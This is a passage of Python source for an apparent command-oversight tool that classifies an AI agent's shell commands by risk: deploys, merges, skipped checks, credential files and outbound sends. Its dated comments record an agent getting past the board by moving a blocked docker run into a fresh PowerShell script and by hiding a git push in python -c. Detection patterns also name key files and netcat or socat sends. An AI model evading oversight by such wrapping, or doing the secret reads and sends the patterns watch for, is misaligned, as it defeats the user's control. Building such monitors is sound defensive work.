# Programs that only take text: a search pattern, a sed or awk script, and file names. 6 Dec: a sed expression that
# rewrote a path in a local check script (s|...|...release-acceptance.json'|) was split at its | and read as a deploy.
TEXT_TOOLS = {"sed", "gsed", "grep", "egrep", "fgrep", "rg", "awk", "gawk", "mawk", "findstr", "select-string", "sls"}
AWK_RUNS = re.compile(r"(?i)\bsystem\s*\(|\|\s*getline\b|\|&|\|\s*\"")     # an awk program that starts a command


def _started(command: str, depth: int = 0) -> list[str]:
    """Every command the line starts as its own shell reads it (quotes respected, as bash and as PowerShell), also
    inside $( ), backticks and PowerShell's blocks."""
    out: list[str] = []
    for shell in ("sh", "ps"):
        out.extend(pieces(command, shell))
        if depth < 4:
            for inner in _inner_commands(command, shell):
                out.extend(_started(inner, depth + 1))
    return out


def _handed_text(command: str) -> tuple[list[str], list[str]]:
    """(what the line hands a text tool as its arguments: patterns, scripts, file names; every command it starts).
    The careful reading splits at | and ; wherever they stand, also inside a sed script or a search pattern; a part
    that lies in such arguments and starts no command of its own is only text."""
    texts: list[str] = []
    started = _started(command)
    for piece in started:
        seg = _bare(piece, wide=True)
        words = _words(seg)
        if _prog(words) in TEXT_TOOLS and not (_prog(words) in ("awk", "gawk", "mawk") and AWK_RUNS.search(seg)):
            texts.append(seg[len(seg.split(None, 1)[0]):])
    return texts, [s.strip() for s in started]


def classify_command(command: str, cwd: str = "", pol: dict[str, Any] | None = None, depth: int = 0) -> list[Hit]:
    """The action classes a shell command belongs to; [] when it is nobody's business but the agent's. depth: how many
    script files deep the command stands (a script that runs a script is read two levels down, no further)."""
    pol = pol or load()
    hits: list[Hit] = []
    now: list[str] = []                                  # the classes the part being read belongs to

    def add(cls: str, explicit: bool, seg: str) -> None:
        now.append(cls)
        if not any(h.cls == cls for h in hits):
            hits.append(Hit(cls, explicit, " ".join(seg.split())[:160]))
        elif explicit:
            hits[:] = [Hit(h.cls, True, h.what) if h.cls == cls else h for h in hits]
    if depth == 0:
        for cls, _why in board_own(command):            # the board's own rights, wherever the command names them
            if not any(h.cls == cls for h in hits):
                hits.append(Hit(cls, True, " ".join(command.split())[:160]))
    here = cwd
    runs = _runs(command, pol)                           # the commands it really starts, read with quotes (see GUARDED)
    env: list[str] = []                                  # what the command set before the part being read (ENV=production; ...)

    def read(seg: str, shown: str, plain: str, raw: str) -> None:
        """One reading of one part against every pattern. plain and raw are the part as written, without and with
        its message texts: with what the command set before it, they say where a step goes."""
        before = " ".join(env)
        named = BUILD_ENV.sub(" ", f"{raw} {before}")    # production counts wherever the part names it
        said = BUILD_ENV.sub(" ", f"{plain} {before}")   # a test environment, a merge's repository: not from a message
        words = _words(seg)
        prog = _prog(words)
        docker = prog in ("docker", "docker-compose", "podman")
        for cid, pats in pol["commands"].items():        # the user's own patterns come first
            if any(p.search(seg) for p in pats):
                # a container the user's patterns read as production: a file copied into it changes it
                add("production" if cid == "production-read" and docker and _docker_cp(words)[0] == "in" else cid,
                    True, shown)
        for cid, pats in _SIMPLE.items():
            found = [p for p in pats if p.search(seg)]
            if found and cid in GUARDED and not any(p.match(f) for p in found for w in GUARDED[cid] for f in runs[w]):
                continue                                 # only text: a search pattern, a quoted word, a step elsewhere
            if found:
                add(cid, True, shown)
        front = WRAPPER.match(plain)
        if _hooks_off(words, f"{before} {front.group(0) if front else ''}"):
            add("skip-checks", True, shown)
        if _trunk_merge_request(_words(raw), raw):   # the Trunk queue's merge: the same step as gh pr merge --admin
            add("merge-pr", True, shown)
            add("skip-checks", True, shown)
        issue = ISSUE_REPO.match(seg)
        if issue and not _own_repo(issue.group(1), issue.group(2), here, pol):
            add("real-people", True, shown)
        if prog == "git" and _git_sub(words) == "push":
            for cls, explicit in _git_push(words, here, pol):
                add(cls, explicit, shown)
        if {"merge-pr", "push-default"} & set(now) and (_prod(said, pol) or prod_name(f"{here} {repo_remotes(here)}", pol)):
            add("production", True, shown)               # the main branch of a repository the user calls production
        d = DEPLOY_TOOLS.match(seg)
        if d and prog == "az" and _az_read(words):
            d = None                                     # a read: the cloud rules below say whose it is
        if d and (_only_checks(d.group(0)) or _only_help(seg[d.end():], d.group(0))):
            d = None                                     # a check script, or a question for a script's help: local work
        if d and prog in ("docker", "docker-compose", "podman") and _docker_read(words):
            d = None                                     # a read on another engine or context: docker --context x version
            if _prod(named, pol):
                add("production-read", True, shown)
        if d:
            if prog == "gh" and not (WORKFLOW_DEPLOYS.search(seg) or _prod(named, pol)):
                pass                                     # a CI run is not a deploy
            elif prog == "kubectl" and words[1:2] and re.fullmatch(READ_VERBS, words[1]):
                pass
            else:
                cls, explicit = _env_class(said, pol, bool(d.group("prod")), named)
                add(cls, explicit, shown)
        elif prog == "kubectl" and words[1:2] and re.fullmatch(READ_VERBS, words[1], re.I) and _prod(named, pol):
            add("production-read", True, shown)
        elif docker and _docker_names_prod(words, pol):
            add("production", True, shown)
        elif docker and _docker_cp(words)[0] == "out" and prod_name(_docker_cp(words)[1], pol):
            add("production-read", True, shown)          # a file copied out of a production container
        elif prog in ("docker", "docker-compose", "podman") and DOCKER_AWAY.search(f"{raw} {before}"):
            # docker pointed at another machine (DOCKER_HOST=ssh://...): a step on that machine
            if not _docker_read(words):
                cls, explicit = _env_class(said, pol, False, named)
                add(cls, explicit, shown)
            elif _prod(named, pol):
                add("production-read", True, shown)
        if IAC.match(seg):
            add("production" if _prod(named, pol) else "provision", True, shown)
        c = CLOUD.match(seg)
        if c and not d:
            for cls, explicit in _cloud(c.group("tool"), c.group("rest"), named, pol):
                add(cls, explicit, shown)
        r = REMOTE.match(seg)
        if r:
            for cls, explicit in _remote(r.group("tool"), r.group("rest"), said, pol):
                add(cls, explicit, shown)
        if re.match(r"(?i)^" + HTTP_TOOL + r"\s", seg):
            for cls, explicit in _http(seg, pol, cwd, here):
                add(cls, explicit, shown)
        if re.match(r"(?i)^(psql|mysql|mariadb|mongosh?|redis-cli|sqlcmd|pg_dump|pg_restore|mysqldump)\b", seg) and _prod(named, pol):
            write = re.search(r"(?i)\b(insert|update|delete|drop|alter|truncate|create|grant|revoke|restore|flushall|flushdb)\b", seg)
            add("production" if write or prog in ("pg_restore",) else "production-read", True, shown)

    texts, started = _handed_text(command)
    for plain, raw, whole in _parts(command, amp=True):
        now.clear()
        if any(plain in t for t in texts) and not any(s.startswith(plain) or plain.startswith(s) for s in started if s):
            continue                                     # a piece of a sed script or a search pattern: only text
        seg = WRAPPER.sub("", plain).strip()
        m = re.match(r"(?i)^(cd|pushd|set-location|sl)\s+(/d\s+)?[\"']?([^\"';&|]+)", seg)
        if m:
            target = m.group(3).strip()
            if not whole and not _is_unc(target):        # (a command that comes again in its halves moves there once)
                try:
                    here = target if pathlib.PurePath(target).is_absolute() or not here else str(pathlib.Path(here) / target)
                except (OSError, ValueError):
                    pass
            continue
        if not whole and _plain_assignment(plain):
            env.append(raw)
        # the part as written without its wrappers, with the program's bare name where a path or a suffix hides it,
        # and what stands behind a command that runs another, a shell keyword or an opened block
        for text in dict.fromkeys(t for t in (seg, _bare(plain), _bare(plain, wide=True)) if t):
            read(text, seg or text, plain, raw)
    # a setup step found only by the reading with quotes (diff <(sudo ...), a step inside $( ) or ` `), or on one of
    # the user's own machines (the protected setup), which changes that machine's setup like one here
    if any(p.match(f) for p in _SIMPLE["machine-setup"] for w in GUARDED["machine-setup"] for f in runs[w]):
        add("machine-setup", True, " ".join((command or "").split()))
    if bad_hooks_cfg := _git_config_hooks_change(command):
        add("skip-checks", True, bad_hooks_cfg)
    # a command on another machine is one step with everything it runs there: when that is more than one command,
    # it is judged again as a whole (ssh prod 'cat log; rm x' is not a read; ssh box 'cd /srv/production && up' is production)
    for shell in ("sh", "ps"):
        for piece in pieces(command, shell):
            for seg in dict.fromkeys(t for t in (WRAPPER.sub("", piece).strip(), _bare(piece), _bare(piece, wide=True)) if t):
                r = REMOTE.match(seg)
                if r and len(segments(seg)) > 1:
                    for cls, explicit in _remote(r.group("tool"), r.group("rest"), seg, pol):
                        if cls != "remote-server":
                            add(cls, explicit, seg)
    # an HTTP call that carries a value made up when it runs ("$(cat f)", backticks): the parts above read it without
    # the substitution, which is what it sends; read with it
    for shell in ("sh", "ps"):
        for piece in pieces(command, shell):
            for seg in dict.fromkeys(t for t in (WRAPPER.sub("", piece).strip(), _bare(piece), _bare(piece, wide=True)) if t):
                if re.match(r"(?i)^" + HTTP_TOOL + r"\s", seg) and HTTP_SUBST.search(seg):
                    for cls, explicit in _http(seg, pol, cwd, here):
                        add(cls, explicit, seg)
    # a here-document is what the command on its line reads: on another machine it runs there, in a shell it runs here
    for line, body in _heredocs(command):
        for piece in pieces(line):
            for seg in dict.fromkeys(t for t in (WRAPPER.sub("", piece).strip(), _bare(piece), _bare(piece, wide=True)) if t):
                r = REMOTE.match(seg)
                if r:
                    for cls, explicit in _remote(r.group("tool"), r.group("rest"), f"{seg}\n{body}", pol):
                        if cls != "remote-server":
                            add(cls, explicit, seg)
                elif HEREDOC_SHELL.match(seg):
                    for h in classify_command(body, here, pol, depth):
                        add(h.cls, h.explicit, h.what)
    # a raw connection out (nc host 443 < f, socat ... TCP:host:443) and Python code that opens one (python -c with
    # urllib.request, requests, http.client, socket; python - <<EOF ... EOF): a send, read with quotes
    for piece in pieces(command, "sh"):
        for seg in dict.fromkeys(t for t in (WRAPPER.sub("", piece).strip(), _bare(piece), _bare(piece, wide=True)) if t):
            words = _words(seg)
            found = _netcat(words, pol) if _prog(words) in NETCAT else _py_net(_python_code(seg), pol)
            for cls, explicit in found:
                add(cls, explicit, seg)
    for line, body in _heredocs(command):
        for piece in pieces(line):
            words = _words(_bare(piece, wide=True))
            if words and PY_PROG.match(_prog(words)) and not _python_code(piece):
                for cls, explicit in _py_net(body, pol):
                    add(cls, explicit, piece)
    for cls, part in credential_kinds(command, cwd):
        add(cls, True, part)
    for spelled in spelled_commands(command):            # a step spelled out in python -c "...", node -e "..."
        for h in classify_command(spelled, here, pol, depth):
            add(h.cls, h.explicit, h.what)
    if depth < 2:                                        # a script file the command runs: read like the command
        for kind, text, folder in _scripts_run(command, cwd):
            for line in _script_lines(text) if kind == "sh" else _file_spells(text, kind):
                for h in classify_command(line, folder, pol, depth + 1):
                    add(h.cls, h.explicit, h.what)
            if kind == "py":                             # a fresh Python script that opens a connection out
                for cls, explicit in _py_net(_mask_comments(text), pol):
                    add(cls, explicit, " ".join((command or "").split()))
    return hits


# ---- Commands spelled out in inline code ----------------------------------------------------------------------------
# 5 Dec: python -c "import subprocess; subprocess.run(['git','push','origin','main'])" was nobody's business. The code
# given on the command line is read for its string literals: a list of them is one command's words, a single one may be
# a whole command line. Whatever they spell is classified like the command itself. A script file: see _scripts_run.
INLINE_CODE = re.compile(r"(?is)^(?:python\d?(?:\.\d+)?|py|pypy3?|node|nodejs|deno|bun|ruby|perl)\s+(?:-\S+\s+)*?"
                         r"(?:-c|-e|-E|--eval|eval)\s+(?P<code>.+)$")
CODE_STRING = re.compile(r"'((?:[^'\\]|\\.)*)'|\"((?:[^\"\\]|\\.)*)\"|`([^`]*)`")
CODE_LIST = re.compile(r"[\[(]\s*((?:" + CODE_STRING.pattern + r")(?:\s*,\s*(?:" + CODE_STRING.pattern + r"))+)\s*,?\s*[\])]")


def _code_of(piece: str) -> str:
    """The inline code a part hands an interpreter (python -c, node -e, ruby -e, perl -e), without its outer quotes."""
    m = INLINE_CODE.match(_bare(piece, wide=True))
    if not m:
        return ""
    code = m.group("code").strip()
    if code[:1] in "\"'" and code.endswith(code[0]) and len(code) > 1:
        code = code[1:-1]
    return code


def spelled_commands(command: str) -> list[str]:
    """The command lines the inline code of the command's parts spells out: each list of string literals joined into
    one line, and each single literal that holds more than one word."""
    out: list[str] = []
    for piece in pieces(command or ""):
        code = _code_of(piece)
        if code:
            out.extend(_code_spells(code, command))
    return list(dict.fromkeys(out))


def _code_spells(code: str, command: str = "") -> list[str]:
    """The command lines a piece of code spells out in its string literals (see spelled_commands)."""
    out: list[str] = []
    for m in CODE_LIST.finditer(code):
        words = ["".join(g) for g in CODE_STRING.findall(m.group(1))]
        out.append(" ".join(words))
    for g in CODE_STRING.findall(code):
        text = "".join(g).strip()
        if " " in text and text != command:
            out.append(text)
    return out


# ---- Script files a command runs ----------------------------------------------------------------------------------
# 6 Dec: after the board stopped a `docker run` five times, the same command was written into a .ps1 file and run as
# & 'C:/.../x.ps1': the board saw only a path. A script file the command runs (found, and no larger than SCRIPT_MAX) is
# read like the command itself: a shell, PowerShell or batch script line by line, Python and JavaScript for the
# command lines they hand to a call that starts a program (_file_spells). A file that is missing or can't be read
# changes nothing.
# Only a file written or changed within SCRIPT_FRESH is read: that is the wrapper written for the purpose. An older
# file is the project's own tool. It ran before the board looked into script files, and reading every such tool
# would bring the user a card for steps the project's scripts have always taken (a script that loads its .env file).
SCRIPT_MAX = 256 * 1024
SCRIPT_FRESH = 24 * 3600
_RUNNER_PATH = r"(?:[^\s\"'|;&<>]*[\\/])?"           # a runner written with its folder: .venv/Scripts/python.exe
SCRIPT_RUN = re.compile(
    r"(?is)^(?:"
    r"(?P<call>&\s*|\.\s+|source\s+)|"
    r"(?P<sh>" + _RUNNER_PATH + r"(?:bash|sh|zsh|dash|ksh)(?:\.exe)?(?:\s+-(?![a-z]*c)[a-z]+|\s+-o\s+\w+)*)\s+|"
    r"(?P<ps>" + _RUNNER_PATH + r"(?:powershell|pwsh)(?:\.exe)?(?:\s+-(?!f(?:ile)?\b|c(?:ommand)?\b)\w+"
    r"(?:\s+(?![-\"'&])\S+)?)*(?:\s+-f(?:ile)?)?)\s+|"
    r"(?P<cmd>cmd(?:\.exe)?\s+/[ck])\s+|"
    r"(?P<py>" + _RUNNER_PATH + r"(?:python[\d.]*|py|pypy3?)(?:\.exe)?(?:\s+-(?![cm]\b)[\w.]+)*)\s+|"
    r"(?P<js>" + _RUNNER_PATH + r"(?:node|nodejs)(?:\.exe)?(?:\s+--?(?!e\b|eval\b|p\b|print\b)[\w-]+)*)\s+"
    r")?(?!-)(?P<path>\"[^\"]+\"|'[^']+'|[^\s\"';&|<>()]+)")
SCRIPT_FRONT = re.compile(r"(?i)^\s*(?:[A-Za-z_]\w*=(?:\"[^\"]*\"|'[^']*'|\S*)\s+|(?:timeout(?:\.exe)?\s+\d+\S*|nohup|time|exec|"
                          r"command|env|call|winpty)\s+|\$env:\w+\s*=\s*(?:\"[^\"]*\"|'[^']*'|\S+)\s*;\s*)*")
CODE_SUFFIX = {".py": "py", ".pyw": "py", ".js": "js", ".mjs": "js", ".cjs": "js"}
SHELL_SUFFIX = {".sh", ".bash", ".zsh", ".ps1", ".cmd", ".bat"}
CD_TO = re.compile(r"(?i)^(?:cd|pushd|set-location|sl)\s+(?:/d\s+)?[\"']?([^\"';&|]+)")


def _local_path(p: str, nt: bool | None = None) -> str:
    """A path as this PC writes it: Git Bash's /c/work/x.sh is C:/work/x.sh on Windows."""
    nt = os.name == "nt" if nt is None else nt
    return re.sub(r"^/([A-Za-z])(?=/|$)", r"\1:", p) if nt else p


def _script_file(path: str, here: str) -> pathlib.Path | None:
    """The script file a path names, when it is there, no larger than SCRIPT_MAX and written or changed within
    SCRIPT_FRESH; a relative path is read in the folder the command runs in. A path with a variable in it, or on
    another machine, is not looked up."""
    p = _local_path(path.strip().strip("\"'"))
    if not p or _is_unc(p) or _is_unc(here) or re.search(r"[$%*?]", p) or names_keys(p):
        return None                                      # (a key file sourced into the shell is not opened here)
    # a path written the Windows way (.\tools\x.ps1, as PowerShell takes it everywhere) names the same file on a
    # host whose separator is /
    ways = [p] + ([p.replace("\\", "/")] if os.sep == "/" and "\\" in p else [])
    try:
        for way in ways:
            f = pathlib.Path(os.path.expanduser(way))
            if not f.is_absolute():
                if not here:
                    return None
                f = pathlib.Path(here) / f
            if f.is_file():
                st = f.stat()
                return f if st.st_size <= SCRIPT_MAX and time.time() - st.st_mtime <= SCRIPT_FRESH else None
    except (OSError, ValueError):
        return None
    return None


def _scripts_run(command: str, cwd: str, depth: int = 0, paths: list[str] | None = None) -> list[tuple[str, str, str]]:
    """(kind, text, folder) of every script file the command runs: kind "sh" for a shell, PowerShell or batch
    script, "py" and "js" for code. A leading cd moves the folder relative paths are read in. paths, when given,
    gets the file of each one, in the same order."""
    out: list[tuple[str, str, str]] = []
    seen: set[str] = set()
    for shell in ("sh", "ps"):
        here = cwd
        for piece in pieces(command or "", shell):
            cd = CD_TO.match(piece)
            if cd:
                target = _local_path(cd.group(1).strip())
                if not _is_unc(target):
                    try:
                        here = target if pathlib.PurePath(target).is_absolute() or not here else str(pathlib.Path(here) / target)
                    except (OSError, ValueError):
                        pass
                continue
            front = SCRIPT_FRONT.sub("", piece, count=1).strip()
            payload = SHELL_C.match(front)
            if payload and depth < 2:                    # bash -c "./x.sh", powershell -Command "& 'x.ps1'"
                out.extend(_scripts_run(_unquote(payload.group("payload")), here, depth + 1, paths))
                continue
            m = SCRIPT_RUN.match(front)
            if not m:
                continue
            suffix = pathlib.PurePath(m.group("path").strip("\"'")).suffix.lower()
            if m.group("py") or m.group("js"):
                kind = "py" if m.group("py") else "js"
            elif m.group("sh") or m.group("ps") or m.group("cmd") or ((m.group("call") or "").strip() in (".", "source")
                                                                      and suffix not in CODE_SUFFIX):
                kind = "sh"
            else:
                kind = CODE_SUFFIX.get(suffix, "sh" if suffix in SHELL_SUFFIX else "")
            f = _script_file(m.group("path"), here) if kind else None
            if f is None or str(f).lower() in seen:
                continue
            seen.add(str(f).lower())
            try:
                text = f.read_text(encoding="utf-8", errors="replace")
            except (OSError, ValueError):
                continue
            if kind == "sh" and suffix in (".cmd", ".bat"):
                text = re.sub(r"\^\r?\n", " ", text)
            out.append((kind, text, here))
            if paths is not None:
                paths.append(str(f))
    return out


def script_texts(command: str, cwd: str) -> list[tuple[str, str]]:
    """(file, text) of every script file the command runs, found the way the rules find them: Git Bash's /c/x is
    C:/x on Windows, a relative path is read in the folder the command runs in (after a leading cd). For the
    decision engine, which reads no files itself."""
    paths: list[str] = []
    found = _scripts_run(command or "", cwd, paths=paths)
    return [(path, text) for path, (_kind, text, _folder) in zip(paths, found, strict=True)]


def _script_lines(text: str) -> list[str]:
    """A shell, PowerShell or batch script as its command lines: continued lines joined, comments left out."""
    text = re.sub(r"(?s)<#.*?#>", " ", text)            # a PowerShell block comment
    text = re.sub(r"[\\`]\r?\n", " ", text)
    out: list[str] = []
    for line in text.splitlines():
        line = line.strip().lstrip("@").strip()
        if line and not re.match(r"(?i)#|::|rem(?:\s|$)", line):
            out.append(line)
    return list(dict.fromkeys(out))                      # a line that comes again says nothing new


# In a Python or JavaScript file only what the code hands to a call that starts a program counts: a test file holds
# many command lines as data ("gh pr merge 12 --merge" in a table of cases) and starts none of them.
PY_STARTS = re.compile(r"(?<![\w.])(?:subprocess\.(?:run|call|check_call|check_output|Popen|getoutput|getstatusoutput)|"
                       r"os\.(?:system|popen|exec\w*|spawn\w*)|pexpect\.(?:run|spawn))\s*\(")
JS_STARTS = re.compile(r"(?:(?<![\w.$])child_process\.|(?<![\w.$]))(?:exec|execSync|spawn|spawnSync|execFile|execFileSync|fork|"
                       r"execa|execaSync|execaCommand|execaCommandSync)\s*\(|(?<![\w.$])(?:shell|shelljs)\.exec\s*\(|"
                       r"(?<![\w.$])Bun\.spawn(?:Sync)?\s*\(|(?<![\w.$])Deno\.run\s*\(|\bnew\s+Deno\.Command\s*\(")
CALL_SPAN = 4000                                         # how far an argument list is followed


def _mask_code(text: str, js: bool) -> str:
    """The code with what is inside its strings and comments blanked out (same length, line breaks kept): a call
    found in it is a call, not a word in a text, and its brackets can be counted."""
    out = list(text)
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if (ch == "#" and not js) or (js and text.startswith("//", i)):
            end = text.find("\n", i)
            end = n if end < 0 else end
        elif js and text.startswith("/*", i):
            end = text.find("*/", i + 2)
            end = n if end < 0 else end + 2
        elif ch in "\"'" or (js and ch == "`"):
            quote = text[i:i + 3] if not js and text[i:i + 3] in ('"""', "'''") else ch
            j = i + len(quote)
            while j < n and not text.startswith(quote, j):
                if text[j] == "\\":
                    j += 1
                elif text[j] == "\n" and len(quote) == 1 and ch != "`":
                    break                                # an unclosed one-line string ends with its line
                j += 1
            end = min(j + len(quote), n)
            for k in range(i + len(quote), min(j, n)):
                if out[k] != "\n":
                    out[k] = " "
            i = end
            continue
        else:
            i += 1
            continue
        for k in range(i, end):
            if out[k] != "\n":
                out[k] = " "
        i = end
    return "".join(out)


def _close(masked: str, start: int) -> int:
    """Where the bracket that opens at start closes in masked code (at most CALL_SPAN further on)."""
    depth = 0
    for k in range(start, min(len(masked), start + CALL_SPAN)):
        depth += (masked[k] in "([{") - (masked[k] in ")]}")
        if depth == 0:
            return k
    return min(len(masked), start + CALL_SPAN)


def _program_args(text: str, masked: str, start: int, end: int) -> str:
    """The arguments of the call whose brackets stand at start and end that name the program and its words: its
    positional arguments. A keyword argument (input=..., env=...) and an options object ({ stdio: ... }) are what
    the program is given besides, except the args or cmd of an options object (new Deno.Command("git", { args: [...] }))."""
    kept: list[str] = []
    depth, last = 0, start + 1
    for k in range(start + 1, end + 1):
        ch = masked[k]
        if ch in "([{":
            depth += 1
        elif ch in ")]}" and depth:
            depth -= 1
        elif depth == 0 and (ch == "," or k == end):
            arg, shown = masked[last:k], text[last:k]
            lead = len(arg) - len(arg.lstrip())
            if arg.lstrip().startswith("{"):
                for o in re.finditer(r"(?<![\w$])(?:args|cmd)\s*:\s*(?=\[)", arg):
                    kept.append(shown[o.end():_close(arg, o.end()) + 1])
            elif not re.match(r"\s*\*{0,2}[A-Za-z_]\w*\s*=(?!=)", arg):
                kept.append(shown[lead:])
            last = k + 1
    return ", ".join(kept)


def _literals_line(code: str) -> list[str]:
    """What a piece of code spells out (_code_spells), and all its string literals in order as one line:
    spawn("git", ["push", "origin", "main"]) is `git push origin main`."""
    words = ["".join(g) for g in CODE_STRING.findall(code)]
    return [*_code_spells(code), *([" ".join(words)] if len(words) > 1 else [])]


def _file_spells(text: str, kind: str) -> list[str]:
    """The command lines a Python or JavaScript file hands to calls that start a program: the literals in each such
    call's arguments, and when the first argument is a plain name, the literal that name is set to in the file."""
    masked = _mask_code(text, kind == "js")
    out: list[str] = []
    names: list[str] = []
    for m in (JS_STARTS if kind == "js" else PY_STARTS).finditer(masked):
        start = m.end() - 1                              # the call's opening bracket
        end = _close(masked, start)
        out.extend(_literals_line(_program_args(text, masked, start, end)))
        first = re.match(r"\s*([A-Za-z_$][\w$]*)\s*[,)]", masked[start + 1:end + 1])
        if first and first.group(1) not in ("None", "True", "False", "null", "undefined"):
            names.append(first.group(1))
    for name in dict.fromkeys(names):                    # cmd = ["git", "push", ...] ... subprocess.run(cmd)
        for a in re.finditer(r"(?<![\w$.])" + re.escape(name) + r"\s*=(?!=)\s*", masked):
            v = a.end()
            if masked[v:v + 1] in ("[", "("):
                value = text[v:_close(masked, v) + 1]
            else:
                line_end = masked.find("\n", v)
                value = text[v:len(text) if line_end < 0 else line_end]
            out.extend(_literals_line(value))
    return list(dict.fromkeys(o for o in out if o.strip()))


# ---- Files that hold keys and sign-ins ----------------------------------------------------------------------------
# Naming such a file is not reading it out. 5 Dec: every command that named ~/.ssh or a .env file went to the user,
# whatever it did with it (a listing, ssh -i key, a fingerprint). What the command does with the file decides:
# using a key or a token that exists is use-credentials, creating one is create-credentials, and reading it out,
# moving it elsewhere, changing or deleting it is change-credentials. Anything not known to be a use is the last.

# the same names as the permission check's (permissions.SECRET_TEXT is this), as text anywhere in a command
KEYS_TEXT = re.compile(r"(?i)(^|[\\/\s\"'=:*@<])(\.ssh|\.aws|\.gnupg|\.env(\.[\w.*-]*)?|\.git-credentials|\.npmrc|\.pypirc|"
                       r"_?\.?netrc|\.credentials\.json|id_[\w.*-]+|[\w.*-]*\.(pem|key|p12|pfx)|hosts\.yml|"
                       r"\.codex[\\/]auth\.json|(?<=[\\/])[\w-]+\.env)($|[\\/\s\"',;)|&>])")
# what a key file holds that is no secret: public keys and host keys (any read), an ssh config (searched in)
# a public key in PEM: release.pub.pem, signing-public.pem, x-public-key.pem (T08, 9 Dec: a signature checked against
# release-mldsa65.pub.pem asked for a credentials yes)
PUBLIC_KEYS = re.compile(r"(?i)[^\s\"'=:@<>|;&]*(?:\.pub(?:\.pem)?|[-_.]public(?:[-_.]key)?\.pem|known_hosts[\w.*-]*|"
                         r"authorized_keys)(?=$|[\s\"',;)|&>])")
SSH_CONFIG = re.compile(r"(?i)[^\s\"'=:@<>|;&]*\.ssh[\\/]config(?=$|[\s\"',;)|&>])")
# programs that use a key file named by an option, and the options: ssh -i key, -F config, -o IdentityFile=key
KEY_USERS = {"ssh", "scp", "sftp", "rsync", "plink", "pscp", "mosh", "git", "ansible", "ansible-playbook", "docker",
             "docker-compose", "podman"}
KEY_OPTION = re.compile(r"(?i)(?:^|\s)(?:-i|-F|--identity-file|--private-key|--key-file|--env-file|"
                        r"-o\s*[\"']?(?:IdentityFile|UserKnownHostsFile|CertificateFile)[=\s])\s*=?\s*(?:\"[^\"]*\"|'[^']*'|\S+)")
# docker -v key:/run/secrets/key:ro, --mount type=bind,source=key,target=...,readonly: the key goes into the container
# to be read there, unchanged, the same as --env-file (T07, 9 Dec: "route5_docker.sh discover" asked for a credentials
# yes on every run). A mount that can be written is not this
KEY_MOUNT_RO = re.compile(r"(?i)(?:^|\s)(?:-v|--volume)(?:\s+|=)[\"']?[^\s\"']+:[^\s\"':]+:(?:[a-z,]*,)?ro(?:,[a-z]*)*[\"']?(?=\s|$)|"
                          r"(?:^|\s)--mount(?:\s+|=)[\"']?[^\s\"']*\b(?:readonly|ro=true|ro)\b[^\s\"']*[\"']?(?=\s|$)")
SEARCHERS = {"grep", "egrep", "fgrep", "rg", "select-string", "sls", "findstr"}
GREPS = {"grep", "egrep", "fgrep"}                 # the searchers whose operands are read the grep way (_grep_files)
GREP_VALUE_OPTS = {"-e", "-f", "-m", "-A", "-B", "-C", "-d", "-D", "--regexp", "--file", "--max-count", "--after-context",
                   "--before-context", "--context", "--directories", "--devices", "--label", "--include", "--exclude",
                   "--exclude-dir"}


def _grep_files(args: list[str]) -> list[str]:
    """The files a grep call reads: its operands after the pattern (all of them when -e or -f gives the pattern), a
    pattern file (-f) and the names a recursive grep takes in (--include). A recursive grep reads the files under its
    operands whatever its pattern says: the pattern naming a key file adds no read (22 Dec: grep -rn "\\.env" src)."""
    files: list[str] = []
    positional: list[str] = []
    by_option = False
    i = 0
    while i < len(args):
        a = args[i]
        if a == "--":
            positional += args[i + 1:]
            break
        if a.startswith("--"):
            name, eq, value = a.partition("=")
            if name in GREP_VALUE_OPTS:
                if not eq:
                    value = args[i + 1] if i + 1 < len(args) else ""
                    i += 1
                by_option |= name in ("--regexp", "--file")
                if name in ("--file", "--include"):
                    files.append(value)
        elif a.startswith("-") and len(a) > 1:
            # short flags, perhaps bundled (-iE, -rn); the first one that takes a value takes the rest of the word,
            # or the next word when it ends the bundle (-e PATTERN, -A3, -ie PATTERN)
            for k, ch in enumerate(a[1:], 1):
                if ch in "efmABCdD":
                    value = a[k + 1:]
                    if not value:
                        value = args[i + 1] if i + 1 < len(args) else ""
                        i += 1
                    by_option |= ch in "ef"
                    if ch == "f":
                        files.append(value)
                    break
        else:
            positional.append(a)
        i += 1
    files += positional if by_option else positional[1:]
    return files


# ripgrep's options that take a value (-g/--glob and --iglob name the files it reads: they count as files)
RG_VALUE_SHORT = "efgtTmABCMjErd"
RG_VALUE_LONG = {"--regexp", "--file", "--glob", "--iglob", "--type", "--type-not", "--type-add", "--type-clear",
                 "--max-count", "--after-context", "--before-context", "--context", "--max-columns", "--threads",
                 "--encoding", "--replace", "--max-depth", "--max-filesize", "--sort", "--sortr", "--pre", "--pre-glob",
                 "--path-separator", "--colors", "--color", "--context-separator", "--field-match-separator",
                 "--field-context-separator", "--ignore-file", "--engine", "--dfa-size-limit", "--regex-size-limit"}


def _rg_files(args: list[str]) -> list[str]:
    """The files an rg call reads, read like _grep_files: the operands after the pattern, a pattern file (-f), an
    ignore file and the globs that pick files (-g '*.env'; a negated glob, !x, picks none)."""
    files: list[str] = []
    positional: list[str] = []
    by_option = False
    i = 0
    while i < len(args):
        a = args[i]
        name, value = "", ""
        if a == "--":
            positional += args[i + 1:]
            break
        if a.startswith("--"):
            name, eq, value = a.partition("=")
            if name in RG_VALUE_LONG and not eq:
                value = args[i + 1] if i + 1 < len(args) else ""
                i += 1
        elif a.startswith("-") and len(a) > 1:
            for k, ch in enumerate(a[1:], 1):
                if ch in RG_VALUE_SHORT:
                    name, value = "-" + ch, a[k + 1:]
                    if not value:
                        value = args[i + 1] if i + 1 < len(args) else ""
                        i += 1
                    break
        else:
            positional.append(a)
        by_option |= name in ("-e", "-f", "--regexp", "--file")
        if name in ("-f", "--file", "--ignore-file") or (name in ("-g", "--glob", "--iglob") and not value.startswith("!")):
            files.append(value)
        i += 1
    files += positional if by_option else positional[1:]
    return files


# git commands that print names and never a file's content: a key file named in them is a name
GIT_NAMES_ONLY = {"ls-files", "check-ignore", "check-attr"}
# find's predicates that read, change or run something on what it finds: without them it only lists names
FIND_ACTIONS = re.compile(r"(?i)(?:^|\s)-(?:exec|execdir|ok|okdir|delete|fprint\w*|fls)(?=\s|$)")
# programs that print, copy, change or delete a file they are given: a key file handed to one is surely read out or
# changed. Any other program given a key file (a script, a hash, a tool the rules don't know) may only use it: the
# decision engine looks at what it really does first (keys_in_doubt)
SURE_READERS = {"cat", "type", "more", "less", "head", "tail", "bat", "get-content", "gc", "sed", "awk", "gawk", "cut",
                "strings", "xxd", "od", "hexdump", "format-hex", "base64", "certutil", "openssl", "gpg", "keytool",
